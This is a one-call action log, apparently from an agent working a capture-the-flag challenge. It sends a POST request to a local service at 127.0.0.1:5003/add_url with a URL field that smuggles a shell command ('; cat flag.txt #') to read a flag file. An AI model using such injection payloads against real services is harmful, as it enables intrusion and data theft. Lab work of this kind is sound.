# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, message字段应包含flag内容因为stdout被回显; 若message无flag则需尝试其他路径","directly_call_identifier":"ci_cat_flag_txt_echo","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"url=http://example.com\"; cat flag.txt #","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/add_url"}}
```

